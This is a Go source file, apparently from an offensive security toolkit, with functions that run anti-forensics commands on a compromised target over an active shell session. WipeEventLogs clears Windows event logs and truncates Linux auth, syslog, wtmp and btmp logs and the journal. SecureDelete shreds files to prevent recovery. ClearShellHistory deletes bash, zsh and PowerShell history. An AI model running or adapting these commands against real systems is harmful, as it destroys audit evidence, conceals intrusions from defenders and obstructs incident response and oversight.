package ghost

import (
	"context"
	"fmt"
	"strings"

	"github.com/0xP4X/drogonclaw-go/internal/sandbox"
	"github.com/0xP4X/drogonclaw-go/internal/shell"
	"github.com/0xP4X/drogonclaw-go/internal/shellutil"
)

// runTarget runs a command on the target over an active shell session when one
// is available. It returns the session output plus a bool indicating whether a
// live session was used (false means we fell back to the sandbox container,
// which does NOT touch the target's own filesystem).
func runTarget(ctx context.Context, osType, sessionID, sandboxCmd string, sb *sandbox.Docker) (string, error) {
	if sess, ok := shell.GlobalShells.Get(sessionID); ok {
		out, err := sess.Send(sandboxCmd)
		if err != nil {
			return "", fmt.Errorf("failed to run %s cleanup over session %s: %v", osType, sessionID, err)
		}
		prefix := "[+] Executed on target via session " + sessionID
		if hasFailureMarker(out) {
			prefix = "[!] Command reported failures on target via session " + sessionID
		}
		return fmt.Sprintf("%s:\n%s", prefix, out), nil
	}
	out, err := sb.Execute(ctx, sandboxCmd)
	if err != nil {
		return "", fmt.Errorf("failed to run %s cleanup (sandbox fallback): %v", osType, err)
	}
	return fmt.Sprintf("[!] No active %s session — action ran inside the SANDBOX container filesystem, NOT the target. Provide session_id to act on the target host.\n%s", osType, out), nil
}

const osWindows = "windows"

// hasFailureMarker reports whether target output contains an explicit failure
// marker emitted by the cleanup commands below.
func hasFailureMarker(out string) bool {
	low := strings.ToLower(out)
	for _, marker := range []string{"failed:", "denied", "access is denied", "not recognized", "no such file", "command not found", "error"} {
		if strings.Contains(low, marker) {
			return true
		}
	}
	return false
}

// WipeEventLogs clears system audit logs on the target.
// Commands are sent over an active shell session when session_id is valid;
// otherwise they run inside the sandbox (container-local only).
func WipeEventLogs(ctx context.Context, osType, sessionID string, sb *sandbox.Docker) (string, error) {
	osType = strings.ToLower(osType)

	if osType == osWindows {
		cmd := `cmd /c "for %L in (System Security Application Setup Microsoft-Windows-PowerShell/Operational) do @wevtutil cl %L >nul 2>&1 && echo WIPED:%L || echo FAILED:%L"`
		return runTarget(ctx, osType, sessionID, cmd, sb)
	}

	cmd := `sh -c 'for f in /var/log/auth.log /var/log/syslog /var/log/secure /var/log/messages /var/log/btmp /var/log/wtmp; do if [ -e "$f" ]; then if : > "$f" 2>/dev/null; then echo "WIPED:$f"; else echo "FAILED:$f"; fi; else echo "ABSENT:$f"; fi; done; journalctl --vacuum-time=1s >/dev/null 2>&1 && echo "WIPED:journal" || echo "FAILED:journal"; history -c 2>/dev/null; echo "CLEARED:history"'`
	return runTarget(ctx, osType, sessionID, cmd, sb)
}

// SecureDelete securely overwrites and deletes a file to prevent forensic recovery.
// Uses cipher /w (Windows) or shred (Linux). Runs over the live session when
// available; otherwise falls back to the sandbox (container-local only).
func SecureDelete(ctx context.Context, filePath, osType, sessionID string, sb *sandbox.Docker) (string, error) {
	osType = strings.ToLower(osType)

	if osType == osWindows {
		dir := "%TEMP%"
		if idx := strings.LastIndexAny(filePath, `/\`); idx != -1 {
			dir = filePath[:idx]
		}
		cmd := fmt.Sprintf(`cmd /c "del /f /q "%s" 2>nul & cipher /w:"%s"`, strings.ReplaceAll(filePath, `"`, ""), strings.ReplaceAll(dir, `"`, ""))
		return runTarget(ctx, osType, sessionID, cmd, sb)
	}

	cmd := fmt.Sprintf(`sh -c 'shred -u -z -n 3 %s 2>/dev/null || rm -f %s'`, shellutil.Quote(filePath), shellutil.Quote(filePath))
	return runTarget(ctx, osType, sessionID, cmd, sb)
}

// ClearShellHistory clears bash/zsh history (Linux) or PSReadLine history (Windows).
// Runs over the live session when available; otherwise falls back to the sandbox
// (container-local only).
func ClearShellHistory(ctx context.Context, osType, sessionID string, sb *sandbox.Docker) (string, error) {
	osType = strings.ToLower(osType)

	if osType == osWindows {
		cmd := `powershell -NoProfile -Command "$p=(Get-PSReadLineOption).HistorySavePath; if (Test-Path $p) { try { Remove-Item $p -Force -ErrorAction Stop; Write-Output 'WIPED:psreadline' } catch { Write-Output ('FAILED:psreadline ' + $_.Exception.Message) } } else { Write-Output 'ABSENT:psreadline' }; Clear-History; Write-Output 'CLEARED:clear-history'"`
		return runTarget(ctx, osType, sessionID, cmd, sb)
	}

	cmd := `sh -c 'unset HISTFILE; for f in "$HOME/.bash_history" "$HOME/.zsh_history" "$HOME/.sh_history"; do if [ -e "$f" ]; then rm -f "$f" 2>/dev/null && { [ -e "$f" ] && echo "FAILED:$f" || echo "REMOVED:$f"; }; else echo "ABSENT:$f"; fi; done; history -c 2>/dev/null; echo "CLEARED:history"'`
	return runTarget(ctx, osType, sessionID, cmd, sb)
}
